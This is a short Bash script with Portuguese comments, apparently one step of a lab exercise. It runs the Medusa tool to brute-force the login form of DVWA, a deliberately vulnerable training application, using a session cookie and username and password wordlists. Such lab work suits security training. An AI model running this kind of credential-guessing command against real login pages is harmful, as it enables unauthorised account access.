#!/usr/bin/env bash
# Etapa 3b (opcional) - Página "Brute Force" do DVWA (requisição GET, exige sessão logada).
# Pré-requisito: entre no DVWA pelo navegador, ajuste "DVWA Security" para "low"
# e copie o valor do cookie PHPSESSID (F12 > Armazenamento > Cookies).
source "$(dirname "$0")/_comum.sh"
ALVO="${1:-}"; validar_alvo "$ALVO"
SESSAO="${2:-}"
if [[ -z "$SESSAO" ]]; then
  echo "Uso: $0 <IP_DO_ALVO> <PHPSESSID>" >&2; exit 1
fi

registrar dvwa_brutepage_medusa medusa -h "$ALVO" \
  -U "$WL/usuarios-dvwa.txt" -P "$WL/senhas-dvwa.txt" \
  -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=$SESSAO" \
  -t 2
